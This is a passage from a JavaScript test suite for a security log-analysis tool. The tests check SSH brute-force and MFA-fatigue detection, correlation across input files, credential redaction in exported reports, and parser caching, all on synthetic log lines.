  assert.ok(!pgFind([joinLogInputs([pgGuesses,pgWin])],'success-after-fail'));
  // A new file may independently prove a successful session; previous input does not undermine it.
  assert.ok(myFind([joinLogInputs(['unread sample',guesses+'\n'+win])],'success-after-fail'));
  const name='Signal', redactor=makeRedactor([{user:name}],[]);
  const raw='Signal x\r\n'+INPUT_BOUNDARY+'\r\nSignal y';
  assert.equal(redactInputLog(raw,redactor),'user-1 x\r\n'+INPUT_BOUNDARY+'\r\nuser-1 y');
  assert.deepEqual(parseLogs(redactInputLog(joined,redactor)).lines.map(l=>l.n),[1,3]);
  const w3cHead='#Fields: date time c-ip cs-method cs-uri-stem sc-status cs-username x-example extra';
  const w3cRow='2026-12-24 21:35:44 203.0.113.88 GET /index.html 200 ana - -';
  const vpcHead='start srcaddr dstaddr srcport dstport action tcp-flags';
  const vpcRow='1766455200 10.0.1.15 198.51.100.9 50123 443 ACCEPT 2';
  for(const [head,row,parser] of [[w3cHead,w3cRow,'w3c'],[vpcHead,vpcRow,'aws']]){
    const both=parseLogs([head,row,row].join('\n'));
    assert.deepEqual(both.events.map(e=>e.parser),[parser,parser]);
    const separate=parseLogs(joinLogInputs([[head,row].join('\n'),row]));
    assert.deepEqual(separate.events.map(e=>e.n),[2]);
    assert.deepEqual(separate.unparsed.map(e=>e.n),[4], 'unlabelled custom rows do not inherit another file layout');
    const ownHeaders=parseLogs(joinLogInputs([[head,row].join('\n'),[head,row].join('\n')]));
    assert.deepEqual(ownHeaders.events.map(e=>[e.n,e.parser]),[[2,parser],[5,parser]]);
  }
  const named=(t,what)=>`2026-12-01T10:00:${t}Z office sshd[1]: ${what} password for ana from 203.0.113.80 port 1 ssh2`;
  assert.ok(analyze(joinLogInputs([[named('01','Failed'),named('02','Failed'),named('03','Failed')].join('\n'),named('30','Accepted')])).findings.some(f=>f.rule.id==='success-after-fail'), 'named host login records may still correlate across input files');
  const c={tool:'Signal',log:joined,findings:[]};
  assert.equal(importedCase(c).raw,joined);
  assert.deepEqual(parseLogs(importedCase(c).raw).events,separated.events);
});

test('redaction hides recognized labeled credentials, preserves ordinary status lines and never reverses secret aliases', () => {
  const raw = [
    'password="quoted example \"secret\"" api_key=credential-example-1&next=ok',
    '{"client_secret":"example\\u0020secret","access_token":"example-token-2"}',
    'Authorization: Bearer example.bearer.value Authorization: Basic ZHVtbXk6ZHVtbXk=',
    "passwd='escaped\\' value' refresh_token=example-refresh",
    'sudo: user : PWD=/home/user ; USER=root ; COMMAND=/usr/bin/id',
    "Access denied for user 'sample'@'203.0.113.9' (using password: YES)",
    'Failed password for demo from 203.0.113.9',
    'password=x',
  ];
  const fn=makeRedactor([],raw.map(raw=>({raw})));
  const output=fn(raw.join('\n'));
  for(const secret of ['quoted example','credential-example-1','example-token-2','example.bearer.value','ZHVtbXk6ZHVtbXk=','escaped','example-refresh','example\\u0020secret','password=x']) assert.ok(!output.includes(secret),secret);
  assert.match(output,/password="secret-\d+"/);
  assert.match(output,/api_key=secret-\d+&next=ok/);
  assert.match(output,/Authorization: Bearer secret-\d+ Authorization: Basic secret-\d+/);
  assert.match(output,/password=secret-hidden/);
  assert.match(output,/PWD=\/home\/user/);
  assert.match(output,/using password: YES/);
  assert.match(output,/Failed password for demo/);
  assert.deepEqual(JSON.parse(fn(raw[1])),{client_secret:fn('example secret'),access_token:fn('example-token-2')});
  assert.match(fn('credential-example-1 repeated in a field'),/^secret-\d+ repeated/);
  assert.match(fn('note token=additional-secret'),/note token=secret-\d+/);
  assert.match(fn('password="not closed secret'),/^password="secret-\d+$/);
  assert.equal(fn.reverse('secret-1 secret-2 secret-hidden'),'secret-1 secret-2 secret-hidden');
  assert.doesNotMatch(fn.reverse(output),/credential-example-1|example-token-2|example.bearer.value/);
});

test('labeled credentials are absent from every redacted evidence/report representation, while original proof stays intact', () => {
  const log=[
    ...[1,2,3].map(i=>`2026-12-01T10:00:0${i}Z sample-host sshd[1]: Failed password for sample-user from 203.0.113.80 port 1 ssh2 password="example-credential"`),
    '2026-12-01T10:00:30Z sample-host sshd[1]: Accepted password for sample-user from 203.0.113.80 port 1 ssh2',
    '203.0.113.80 - - [01/Dec/2026:10:00:40 +0000] "GET /sample?api_key=example-query-key HTTP/1.1" 200 100 "-" "sample browser"',
    'unread input Authorization: Bearer example-header-token',
    'unread {"client_secret":"example-json-secret"}'
  ].join('\n');
  const r=analyze(log),fn=makeRedactor(r.events,r.lines);
  const c={...r,log,name:'Redacted case',verdicts:{},notes:{},caseNotes:'password=example-note-secret',cfg:DEFAULTS};
  const md=fn(toMarkdown(c)),json=JSON.stringify(redactDeep(JSON.parse(toJSON(c,{redacted:true})),fn));
  const parts=answerParts(c,fn),pictureText=[parts.name,parts.title,parts.text,parts.heading,...parts.steps,...parts.next].join(' ');
  const evidence=r.findings.find(f=>f.rule.id==='success-after-fail');
  assert.ok(evidence.evidence.some(e=>e.raw.includes('example-credential')));
  for(const output of [md,json,toCSV(c,fn),toHTML(c,md),numberedLogText(r.lines,fn),findingEvidenceText(evidence,fn),JSON.stringify(toNavigator(c,fn)),pictureText,fn(toMessage(c))]){
    for(const secret of ['example-credential','example-query-key','example-header-token','example-json-secret','example-note-secret']) assert.ok(!output.includes(secret),secret);
  }
  assert.equal(JSON.parse(toJSON(c)).log,log);
  assert.match(findingEvidenceText(evidence),/example-credential/);
  assert.match(numberedLogText(r.lines),/example-header-token/);
  assert.match(fn(log),/Authorization: Bearer secret-\d+/);
  assert.match(fn(log),/api_key=secret-\d+/);
});

test('oversized and numerous labeled secrets are masked without creating an unbounded literal index', () => {
  const huge='x'.repeat(30000), many=Array.from({length:550},(_,i)=>`token=example-credential-${i}`);
  const raw=[`password="${huge}"`,...many],fn=makeRedactor([],raw.map(raw=>({raw})));
  assert.ok(fn.map.size<=512);
  const hidden=fn(raw.join('\n'));
  assert.doesNotMatch(hidden,/example-credential-|xxxxxx/);
  assert.match(hidden,/password="secret-hidden"/);
  assert.match(hidden,/token=secret-hidden$/);
  assert.equal(hidden.split('\n').length,raw.length);
});


test('SSH guessing evidence stays with its recorded authentication service and target', () => {
  const line = (at, host, action, user = 'ana', method = 'password') =>
    `2026-12-01T10:00:${at}Z ${host ? host + ' ' : ''}sshd[1]: ${action} ${method} for ${user} from 203.0.113.9 port 22 ssh2`;
  const fails = (host, user = 'ana') => ['01', '02', '03'].map(at => line(at, host, 'Failed', user));
  const inspect = (raw) => analyze(typeof raw === 'string' ? raw : raw.join('\n'));
  const guessed = raw => inspect(raw).findings.find(f => f.rule.id === 'success-after-fail');
  const a = fails('sample-a'), b = fails('sample-b'), unknown = fails('');
  const win = line('30', 'sample-a', 'Accepted'), other = line('30', 'sample-b', 'Accepted'), unnamed = line('30', '', 'Accepted');
  // The unrelated successful login still appears in raw evidence and the
  // ordinary password-guessing finding remains. No critical access proof.
  const cross = inspect([...a, other]);
  assert.deepEqual(cross.events.map(e => e.host), ['sample-a', 'sample-a', 'sample-a', 'sample-b']);
  assert.deepEqual(cross.findings.find(f => f.rule.id === 'brute-force').evidence.map(e => e.n), [1,2,3]);
  assert.ok(!guessed([...a, other]));
  assert.ok(!guessed([a[0], a[1], b[2], win]), 'other named target cannot supply threshold');
  assert.ok(!guessed([...unknown, win]) && !guessed([...a, unnamed]), 'unknown is not a named host');
  assert.ok(!guessed(joinLogInputs([unknown.join('\n'), unnamed])), 'anonymous separate files cannot prove same machine');
  assert.deepEqual(guessed([...unknown, unnamed]).evidence.map(e => e.n), [1,2,3,4]);
  assert.deepEqual(guessed(joinLogInputs([a.join('\n'), win])).evidence.map(e => e.n), [1,2,3,5]);
  assert.deepEqual(guessed([...a, ...b, win]).evidence.map(e => e.n), [1,2,3,7]);
  const screen = (at, result) => `2026-12-01T10:00:${at}Z sample-a screensharingd[1]: Authentication: ${result} :: User Name: ana :: Viewer Address: 203.0.113.9`;
  assert.ok(!guessed([...a, screen('30','SUCCEEDED')]));
  assert.ok(!guessed([...['01','02','03'].map(at => screen(at,'FAILED')), win]));
  // Spraying other accounts on one SSH target remains an investigation
  // lead, and a genuine key success stays explicitly labelled as such.
  const spray = guessed([...fails('sample-a','other'), line('30','sample-a','Accepted')]);
  assert.match(spray.summary,/different account/);
  const key = inspect([...a, line('30','sample-a','Accepted','ana','publickey')]);
  assert.ok(!ids(key).includes('success-after-fail'));
  const review = key.findings.find(f => f.rule.id === 'ssh-login-review');
  assert.deepEqual(review.evidence.map(e => e.n),[1,2,3,4]);
  assert.match(review.summary,/key login/); assert.match(review.summary,/does not establish/);
});


test('harmless decisions rebuild active story links, plans and reports without dropping raw proof', () => {
  const log = SCENARIOS.find(s => s.id === 'breach').text, c = {...caseOf('breach'),log,cfg:{...DEFAULTS},name:'Synthetic review',caseNotes:'',notes:{},plan:{}};
  const dismissed = c.findings.find(f => f.rule.id === 'success-after-fail');
  const sudo = c.findings.find(f => f.rule.id === 'risky-sudo' && f.key === 'deploy');
  const initial = reviewedStorylines(c.findings, c.events, c.cfg, {});
  assert.match(sudo.linkedVia,/followed the deploy login/);
  assert.ok(initial[0].findings.some(f => f.id === dismissed.id));
  const checked = Object.fromEntries(responsePlan(initial[0]).map((p,i)=>[initial[0].src+':'+i,true]));
  const proofs = planCompletionProofs(initial,checked);
  assert.ok(responsePlan(initial[0]).some(p=>/Reset the password and sessions for deploy/.test(p.text)));
  c.verdicts = {[dismissed.id]:'benign'}; c.notes = {[dismissed.id]:'Verified with the owner.'};
  c.storylines = reviewedStorylines(c.findings,c.events,c.cfg,c.verdicts);
  assert.ok(!sudo.linkedVia,'previous inferred attribution is cleared');
  assert.ok(c.findings.includes(dismissed) && c.findings.includes(sudo),'review and independent leads remain inspectable');
  assert.ok(c.storylines.every(s=>s.findings.every(f=>f.id!==dismissed.id)));
  assert.ok(c.storylines.every(s=>!s.stages.includes('Initial Access') || s.findings.some(f=>f.rule.attack.tactic==='Initial Access')));
  const remapped = recheckPlanCompletions(c.storylines,checked,proofs); c.plan=remapped.plan;
  const newSteps=c.storylines.flatMap(s=>responsePlan(s).map((p,i)=>({...p,done:!!c.plan[s.src+':'+i]})));
  assert.ok(remapped.cleared>=1);
  assert.ok(!newSteps.some(p=>/Reset the password|Disable or remove the account sysupdate/.test(p.text)));
  assert.ok(newSteps.some(p=>p.done && /Export this case/.test(p.text)));
  assert.ok(newSteps.some(p=>!p.done && /Block 203.0.113.42/.test(p.text)), 'changed evidence cannot inherit the old positional check');
  const share = exportFindingScope(c), full = exportFindingScope(c,true);
  assert.equal(share.omittedBenign,1); assert.equal(full.findings.length,c.findings.length);
  assert.equal(share.log,log); assert.deepEqual(share.events,c.events);
  for(const report of [toMarkdown(share),toMarkdown(full),toMessage(share),toMessage(full)]) assert.doesNotMatch(report,/The guessing worked|Reset the password and sessions for deploy/);
  assert.doesNotMatch(toMarkdown(share),/Verified with the owner/);
  assert.match(toMarkdown(full),/\*\*Verdict:\*\* benign/); assert.match(toMarkdown(full),/Verified with the owner/);
  const stored = JSON.parse(toJSON(full));
  assert.deepEqual(stored.storylines.flatMap(s=>s.findings).filter(id=>!stored.findings.some(f=>f.id===id)),[]);
  assert.equal(stored.findings.find(f=>f.id===dismissed.id).verdict,'benign');
  assert.ok(stored.reviewProofs[dismissed.id]);
  const opened=importedCase(stored), parsed=analyze(opened.raw);
  const restored=recheckVerdicts(parsed.findings,opened.verdicts,opened.reviewProofs,true);
  assert.equal(restored.verdicts[dismissed.id],'benign'); assert.equal(restored.cleared,0);
  assert.ok(reviewedStorylines(parsed.findings,parsed.events,c.cfg,restored.verdicts).every(s=>s.findings.every(f=>f.id!==dismissed.id)));
  const redacted=importedCase(JSON.parse(toJSON(full,{redacted:true})));
  assert.equal(recheckVerdicts(parsed.findings,redacted.verdicts,redacted.reviewProofs,true).cleared,1,'redacted decisions require re-review');
  assert.equal(redacted.notes[dismissed.id],'Verified with the owner.');
  const undo=reviewedStorylines(c.findings,c.events,c.cfg,{});
  assert.ok(undo.some(s=>s.findings.some(f=>f.id===dismissed.id)));
  assert.match(sudo.linkedVia,/followed the deploy login/);
  assert.equal(recheckPlanCompletions(undo,c.plan,planCompletionProofs(c.storylines,c.plan)).plan[initial[0].src+':2'],undefined,'returning to undecided does not re-check restored reset step');
});

test('all-harmless exports do not imply nothing was originally flagged; ATT&CK context is unscored', () => {
  const log=SCENARIOS.find(s=>s.id==='breach').text, c={...caseOf('breach'),log,cfg:{...DEFAULTS},name:'Synthetic review',caseNotes:'',notes:{},plan:{}};
  c.verdicts=Object.fromEntries(c.findings.map(f=>[f.id,'benign']));
  c.storylines=reviewedStorylines(c.findings,c.events,c.cfg,c.verdicts);
  assert.equal(c.storylines.length,0);
  const cut=exportFindingScope(c), full=exportFindingScope(c,true);
  assert.equal(cut.findings.length,0); assert.equal(cut.events.length,c.events.length);
  assert.match(toMarkdown(cut),/You explained everything Signal flagged/);
  assert.match(toMarkdown(cut),/harmless findings were omitted/);
  assert.doesNotMatch(toMarkdown(cut),/Nothing suspicious found|## Attack storylines/);
  const layer=toNavigator(full);
  assert.ok(layer.techniques.length && layer.techniques.every(t=>t.score===undefined && /benign/.test(t.comment)));
  assert.ok(layer.legendItems.some(t=>t.label==='Marked harmless'));
  assert.equal(toNavigator(cut).techniques.length,0); assert.deepEqual(extractIndicators(full.findings,full.verdicts).addresses,[]);
  const base=c.findings.find(f=>f.rule.id==='success-after-fail');
  const quiet={...base,id:'same-tech',severity:1,title:'Independently observed low severity'}, mixed=toNavigator({name:'Sample',findings:[base,quiet],verdicts:{[base.id]:'benign'}});
  assert.equal(mixed.techniques[0].score,1); assert.match(mixed.techniques[0].comment,/benign/);
});

test('repeat parsing preserves physical lines, independent fields and per-case clocks', () => {
  const pure = new Set(['home','ids','json','web','sysmon','defender','windows','cisco','pfsense','dns','firewall','sshd','sudo','mac','routine','accounts','system']);
  const raw = SCENARIOS.flatMap(s => s.text.split('\n'));
  const ids = new Set();
  for (const text of raw) {
    const single = parseLogs(text, {syslogYear:2026}), a = single.events[0];
    if (!a || !pure.has(a.parser)) continue;
    const p = parseLogs(joinLogInputs(Array(35).fill(text)), {syslogYear:2026});
    assert.equal(p.events.length,35);
    const strip = e => { const {n,id,inputPart,...record}=e; return record; };
    p.events.forEach((e,i) => {
      assert.deepEqual(strip(e),strip(a));
      assert.deepEqual([e.n,e.id,e.inputPart??0],[i*2+1,'e'+(i*2+1),i]);
    });
    assert.notEqual(p.events[0].fields,p.events[1].fields);
    if (a.time) assert.notEqual(p.events[0].time,p.events[1].time);
    for (const key of Object.keys(a.fields || {})) if (a.fields[key] && typeof a.fields[key]==='object') {
      assert.notEqual(p.events[0].fields[key],p.events[1].fields[key]);
    }
    ids.add(a.parser);
  }
  // The bundled cases cover everything in the cache apart from stateless routine
  // messages, which are supplied explicitly below.
  for (const id of [...pure].filter(x=>x!=='routine'&&x!=='mac')) assert.ok(ids.has(id),id);
  for (const line of [
    'Nov 30 08:15:03 sample-host sshd[1]: pam_unix(sshd:session): session opened for user ana(uid=1)',
    'Nov 30 08:15:03 sample-host screensharingd[1]: Authentication: SUCCEEDED :: User Name: ana :: Viewer Address: 203.0.113.9'
  ]) {
    const a=parseLogs(Array(35).fill(line).join('\n'),{syslogYear:2026}).events;
    const b=parseLogs(Array(35).fill(line).join('\n'),{syslogYear:2027}).events;
    assert.equal(a.length,35);assert.equal(b.length,35);
    assert.notEqual(a[0].fields,a[1].fields);
    assert.equal(new Date(a[0].time.time).getUTCFullYear(),2026);
    assert.equal(new Date(b[0].time.time).getUTCFullYear(),2027);
  }
  const coords=JSON.stringify({timestamp:'2026-12-21T02:10:00Z','event.action':'login',outcome:'success',src:'203.0.113.9',user:'ana',source:{geo:{location:{lat:10,lon:20}}}});
  const p=parseLogs(Array(35).fill(coords).join('\n')).events;
  assert.ok(Array.isArray(p[0].fields.at));assert.notEqual(p[0].fields.at,p[1].fields.at);
  p[0].fields.at[0]=99;assert.equal(p[1].fields.at[0],10);
  const layered=JSON.stringify({event:'other',path:[{labels:['sample']}]});
  const nested=parseLogs(Array(35).fill(layered).join('\n')).events;
  nested[0].fields.path[0].labels[0]='modified';
  assert.equal(nested[1].fields.path[0].labels[0],'sample');
  const long='2026-12-21T02:10:00Z sample-host sshd[1]: Accepted publickey for ana from 203.0.113.9 port 22 ssh2 '+'x'.repeat(3000);
  const many=Array.from({length:4100},(_,i)=>'2026-12-21T02:10:00Z sample-host sshd[1]: Failed password for u'+i+' from 203.0.113.9 port 22 ssh2');
  const rows=parseLogs([long,long,...many,many[0]].join('\n')).events;
  assert.equal(rows.length,4103);assert.equal(rows[0].raw,long);assert.equal(rows[1].raw,long);
  assert.equal(rows.at(-1).raw,many[0]);assert.notEqual(rows[2].fields,rows.at(-1).fields);
  // Force the repeat cache on, then exceed its fixed entry and raw-size caps.
  const saturated=parseLogs([...Array(35).fill(many[0]),...many,long,long,many[0]].join('\n')).events;
  assert.equal(saturated.length,4138);assert.equal(saturated.at(-1).raw,many[0]);
  assert.deepEqual(saturated[0].fields,saturated.at(-1).fields);
  assert.notEqual(saturated[0].fields,saturated.at(-1).fields);
});

test('a cached pure parser never hides a higher-priority contextual database record or resets', () => {
  const ssh='\tsshd[1]: Accepted password for ana from 203.0.113.9 port 22 ssh2';
  const ordinary='2026-12-21T02:10:00Z sample-host sshd[1]: Failed password for ana from 203.0.113.9 port 22 ssh2';
  const pg=pgRun(1,777,'SELECT 1','ana');
  const prefix=Array(35).fill(ordinary);
  const p=parseLogs([...prefix,ssh,ordinary,pg,ssh,ordinary,ssh].join('\n'));
  assert.deepEqual(p.events.slice(-6).map(e=>e.parser),['sshd','sshd','postgres','postgres','sshd','sshd']);
  assert.equal(p.events.at(-3).type,'Other PostgreSQL event');
  assert.equal(p.events.at(-1).type,'Successful login');
  assert.equal(p.events.at(-1).time,null);
  const second=parseLogs(joinLogInputs([[...prefix,ssh,pg].join('\n'),ssh]));
  assert.deepEqual(second.events.slice(-3).map(e=>e.parser),['sshd','postgres','sshd']);
  assert.deepEqual(second.events.slice(-3).map(e=>e.n),[36,37,39]);
});


test('SSH review preserves exact method evidence without claiming a guessed password worked', () => {
  const row=(at, result, method, user='sam', host='sample-a', date='2026-12-01', end='Z') =>
    `${date}T02:00:${at}${end} ${host ? host+' ' : ''}sshd[1]: ${result} ${method} for ${user} from 203.0.113.9 port 22 ssh2`;
  const tries=(methods, host='sample-a') => methods.map((m,i)=>row('0'+(i+1),'Failed',m,'sam',host));
  const pwd=tries(['password','password','password']), keys=tries(['publickey','publickey','publickey']);
  const inspect=(rows,cfg=DEFAULTS)=>{
    const raw=Array.isArray(rows)?rows.join('\n'):rows,p=parseLogs(raw), findings=runRules(p.events,cfg);
    return {...p,log:raw,name:'Synthetic SSH',cfg,notes:{},caseNotes:'',plan:{},verdicts:{},findings,storylines:reviewedStorylines(findings,p.events,cfg)};
  };
  const review=c=>c.findings.find(f=>f.rule.id==='ssh-login-review');
  const guessed=c=>c.findings.find(f=>f.rule.id==='success-after-fail');
  for (const [failed,method,words,n] of [
    [pwd,'publickey',/key login/,3], [keys,'password',/Too few recorded password failures/,0],
    [keys,'publickey',/key login/,0], [tries(['password','publickey','password']),'password',/Too few recorded password failures/,2],
    [pwd,'keyboard-interactive/pam',/keyboard-interactive login/,3],
    [tries(['keyboard-interactive/pam','keyboard-interactive/pam','keyboard-interactive/pam']),'keyboard-interactive/pam',/keyboard-interactive login/,0],
  ]) {
    const rows=[...failed,row('10','Accepted',method)], c=inspect(rows), f=review(c);
    assert.ok(!guessed(c)); assert.equal(f.severity,2); assert.deepEqual(f.evidence.map(e=>e.n),[1,2,3,4]); assert.deepEqual(f.triggerLines,[4]);
    assert.deepEqual(f.evidence.map(e=>e.raw),rows); assert.match(f.summary,words); assert.match(f.summary,new RegExp(n+' recorded password failures'));
    assert.ok(!c.storylines.length,'off-hours context for this very login cannot create a false Initial Access stage');
    const a=shortAnswer(c); assert.equal(a.title,'SSH login worth checking'); assert.equal(a.focus,f.id); assert.match(a.text,words);
    assert.doesNotMatch(a.next.join(' '),/reset|block|isolate/i); assert.equal(findingSafeguard(f),null);
    assert.match(meaning(f).join(' '),/do not establish successful password guessing/);
    assert.match(says(f),/Password guessing is unproven/); assert.deepEqual(whoLoggedIn(c.events,c.findings).find(r=>r.user==='sam').flaggedCount,1);
    const md=toMarkdown(c), saved=JSON.parse(toJSON(c));
    assert.match(md,/SSH .* login as "sam"/); assert.doesNotMatch(md,/The guessing worked:|Reset the password and sessions for sam|Block 203\.0\.113\.9 at the firewall/);
    assert.equal(saved.findings.find(g=>g.id===f.id).rule,'ssh-login-review');
    assert.deepEqual(reviewedStorylines(c.findings,c.events,c.cfg,{[f.id]:'benign'}),[],'clearing review must not revive its contextual attack stage');
    if (n<3) {
      const b=c.findings.find(g=>g.rule.id==='brute-force');
      assert.match(b.title,/Repeated SSH sign-in failures/); assert.equal(b.rule.attack.id,'T1110');
      assert.match(meaning(b).join(' '),/Not every failure identifies a password attempt/);
      assert.match(findingSafeguard(b),/Review allowed SSH keys/); assert.equal(prevention({findings:[b]})[0].commands.length,0);
    }
  }
  // Genuine password proof remains, and mixed noise is not counted as password proof.
  let c=inspect([...pwd,row('04','Failed','publickey'),row('10','Accepted','password')]);
  assert.ok(!review(c)); assert.deepEqual(guessed(c).evidence.map(e=>e.n),[1,2,3,5]); assert.ok(c.storylines.some(s=>s.findings.includes(guessed(c))));
  c=inspect([...pwd,row('10','Accepted','publickey'),row('11','Accepted','password')]);
  assert.deepEqual(review(c).triggerLines,[4]); assert.deepEqual(guessed(c).evidence.map(e=>e.n),[1,2,3,5]);
  assert.ok(c.storylines.some(s=>s.findings.includes(guessed(c)))); assert.ok(c.storylines.every(s=>!s.findings.includes(review(c))));
  // Keep a distinct prior login as context without treating the reviewed login as an attack step.
  c=inspect([row('00','Accepted','password').replace('203.0.113.9','192.0.2.10'),...pwd,row('10','Accepted','publickey')]);
  assert.ok(c.findings.some(f=>f.rule.id==='new-source'));
  assert.deepEqual(c.storylines,[], 'new-source and off-hours context must not turn the key login into a break-in');
  c=inspect([...pwd,row('10','Accepted','publickey'),row('11','Accepted','publickey','other')]);
  assert.ok(review(c)); assert.deepEqual(c.storylines,[], 'another key login cannot independently create a false access step');
  assert.ok(c.findings.some(f=>f.rule.id==='off-hours'&&f.key==='other'), 'keep the separate login context in Findings');
  // Time, known target and anonymous input boundaries remain required.
  for(const bad of [
    [...pwd,row('10','Accepted','publickey','sam','other-host')],
    [...pwd,row('10','Accepted','publickey','sam','')],
    [...pwd,row('03','Accepted','publickey')], // equal timestamp cannot prove order
    [...pwd,row('10','Accepted','publickey','sam','sample-a','2026-12-01','')], // different clocks
    joinLogInputs([tries(['password','password','password'],'').join('\n'),row('10','Accepted','publickey','sam','')]),
  ]) assert.ok(!review(inspect(bad)));
  assert.ok(review(inspect(joinLogInputs([pwd.join('\n'),row('10','Accepted','publickey')]))),'same named host across imported files');
  assert.ok(review(inspect([...tries(['password','password','password'],''),row('10','Accepted','publickey','sam','')])),'same unnamed input');
  assert.ok(!review(inspect([row('10','Accepted','publickey')])),'ordinary key success alone stays unflagged by this rule');
  c=inspect(keys);
  assert.match(shortAnswer(c).title,/Repeated sign-in failures, but no sign of access/);
  assert.doesNotMatch(says(c.findings.find(f=>f.rule.id==='brute-force')),/guessing passwords/);
  c=inspect(Array.from({length:6},(_,i)=>row('0'+i,'Failed','publickey','account-'+i)));
  const spray=c.findings.find(f=>f.rule.id==='spray');
  assert.match(spray.title,/SSH failures across accounts/); assert.equal(spray.rule.attack.id,'T1110'); assert.doesNotMatch(says(spray),/password spray/);
  c=inspect(Array.from({length:4},(_,i)=>keys.map(r=>r.replace('203.0.113.9','203.0.113.'+(i+10)))).flat());
  assert.deepEqual(groupFindings(c.findings).map(g=>g.title),['Account "sam" targeted from 4 sources','Repeated SSH sign-in failures: 4 addresses']);
});


test('mixed SSH method review indexes large repeated windows instead of scanning failures for each login', () => {
  const row=(at,result,method,host='sample-a')=>`2026-12-01T02:00:${at}Z ${host} sshd[1]: ${result} ${method} for sam from 203.0.113.9 port 22 ssh2`;
  const failed=one(row('01','Failed','password')), other=one(row('02','Failed','publickey')), win=one(row('10','Accepted','password'));
  const N=4096, events=[]; let reads=0;
  const add=e=>{
    const t=e.time.time;
    events.push({...e,n:events.length+1,time:{...e.time,get time(){reads++;return t;}}});
  };
  for(let i=0;i<N;i++)add(failed);
  add(other);
  for(let i=0;i<N;i++)add(win);
  // A different named host still has a genuine mixed-method review; all
  // repeated accepted passwords above must be skipped quickly and exactly.
  for(const n of ['01','02','03'])add(one(row(n,'Failed','publickey','sample-b')));
  add(one(row('10','Accepted','password','sample-b')));
  // Count indexed timestamp access instead of a wall-clock threshold.
  const reviewRule=RULES.find(r=>r.id==='ssh-login-review'), guessRule=RULES.find(r=>r.id==='success-after-fail');
  const result=reviewRule.run(events,DEFAULTS);
  assert.equal(result.length,1);
  assert.deepEqual(result[0].evidence.map(e=>e.n),[2*N+2,2*N+3,2*N+4,2*N+5]);
  assert.deepEqual(result[0].focus.map(e=>e.n),[2*N+5]);
  assert.ok(reads < N*150,`timestamp reads grew unexpectedly: ${reads}`);
  const guess=guessRule.run(events,DEFAULTS);
  assert.equal(guess.length,1); assert.deepEqual(guess[0].evidence.map(e=>e.n),[...Array.from({length:N},(_,i)=>i+1),N+2]);
  assert.equal(events.length,2*N+5);
  for (const cfg of [{...DEFAULTS,windowMin:'invalid'},{...DEFAULTS,failThreshold:'invalid'},{...DEFAULTS,windowMin:-1},{...DEFAULTS,failThreshold:0}]) {
    assert.deepEqual(reviewRule.run(events,cfg),[]);
    assert.deepEqual(guessRule.run(events,cfg),[]);
  }
  // Check both strict upper boundary and inclusive exact lower boundary on
  // an independent fresh source/input; neither needs a cross-clock guess.
  const edge=['2026-12-01T01:50:00Z sample-a sshd[1]: Failed password for sam from 203.0.113.9 port 22 ssh2',
    row('01','Failed','password'),row('02','Failed','password'),row('10','Accepted','password')];
  const p=parseLogs(edge.join('\n'));
  assert.equal(guessRule.run(p.events,{...DEFAULTS,windowMin:10}).length,0,'over exact lower boundary');
  const q=parseLogs(edge.map((x,i)=>i===0?x.replace('01:50:00','01:50:10'):x).join('\n'));
  assert.deepEqual(guessRule.run(q.events,{...DEFAULTS,windowMin:10})[0].evidence.map(e=>e.n),[1,2,3,4]);
});

test('MFA refusals and later approvals or logins stay in their recorded provider, app, input, source and clock', () => {
  const three=[deny('00:00'),deny('01:00'),deny('02:00')], login=(at='03:00',extra={})=>okta(at,'user.session.start',extra);
  const approved=(at='03:00',extra={})=>okta(at,'user.authentication.auth_via_mfa',{debugContext:{debugData:{factor:'OKTA_VERIFY_PUSH'}},...extra});
  const sent=(at,extra={})=>okta(at,'system.push.send_factor_verify_push',extra);
  const inspect=(rows,cfg=DEFAULTS)=>{
    const raw=Array.isArray(rows)?rows.join('\n'):rows,p=parseLogs(raw),findings=runRules(p.events,cfg);
    return {...p,log:raw,name:'Synthetic sign-ins',cfg,notes:{},caseNotes:'',plan:{},verdicts:{},findings,storylines:reviewedStorylines(findings,p.events,cfg)};
  };
  const find=(c,id)=>c.findings.find(f=>f.rule.id===id), prompt=c=>find(c,'mfa-prompts'), later=c=>find(c,'mfa-worn-down');
  const checkReview=c=>{
    assert.ok(prompt(c)); assert.ok(!later(c)); assert.ok(c.storylines.every(s=>s.findings.every(f=>f.rule.id!=='mfa-prompts')));
    assert.doesNotMatch(toMarkdown(c),/Then .* approved one, which let|Reset the password and sessions for pat@corp\.example/);
  };
  const user='pat@corp.example',ip='203.0.113.9';
  const mswin=J(entraSign(0,{createdDateTime:'2026-12-21T09:03:00Z'}));
  checkReview(inspect([...three,`2026-12-21T09:03:00Z lab sshd[1]: Accepted publickey for ${user} from ${ip} port 22 ssh2`]));
  checkReview(inspect([...three,mswin])); // same username and IP in another provider
  checkReview(inspect([...three,login('02:00')])); // same recorded instant, only two earlier refusals
  checkReview(inspect([...three,login('01:59')]));
  checkReview(inspect([...three,login('03:00',{client:{ipAddress:'192.0.2.1'}})]));
  checkReview(inspect([...three,login('03:00',{client:{ipAddress:null}})]));
  checkReview(inspect(joinLogInputs([three.join('\n'),login()])));
  assert.ok(!prompt(inspect(joinLogInputs([three.slice(0,2).join('\n'),three[2]]))));
  // Named app is exact; an absent app cannot stand in for a recorded different one.
  const app=n=>({target:[{type:'AppInstance',displayName:n}]});
  const named=['00:00','01:00','02:00'].map(at=>deny(at,app('Sample Portal')));
  checkReview(inspect([...named,login('03:00',app('Other Portal'))]));
  checkReview(inspect([...named,login()]));
  assert.deepEqual(later(inspect([...named,login('03:00',app('Sample Portal'))])).evidence.map(e=>e.n),[1,2,3,4]);
  // Source-less and placeholder address records can be reviewed, but not linked to a successful login.
  for(const source of [null,'-', 'unknown','0.0.0.0','::','999.0.0.1']){
    const opt={client:{ipAddress:source}}, rows=['00:00','01:00','02:00'].map(at=>deny(at,opt));
    const c=inspect([...rows,login('03:00',opt)]);
    checkReview(c);assert.deepEqual(prompt(c).srcs,[]);assert.match(prompt(c).summary,/no single source/);
  }
  const varied=['00:00','01:00','02:00'].map((at,i)=>deny(at,{client:{ipAddress:'203.0.113.'+(i+9)}}));
  const multiple=inspect([...varied,login()]);
  checkReview(multiple);assert.deepEqual(prompt(multiple).srcs,[]);
  // Provider thresholds cannot be assembled from different services.
  const entraDeny=(min,extra={})=>J(entraSign(500121,{createdDateTime:`2026-12-21T09:0${min}:00Z`,status:{errorCode:500121,additionalDetails:'MFA denied; user declined'},...extra}));
  assert.ok(!prompt(inspect([three[0],three[1],entraDeny(2),entraDeny(1)])));
  const entra=inspect([entraDeny(0),entraDeny(1),entraDeny(2),mswin]);
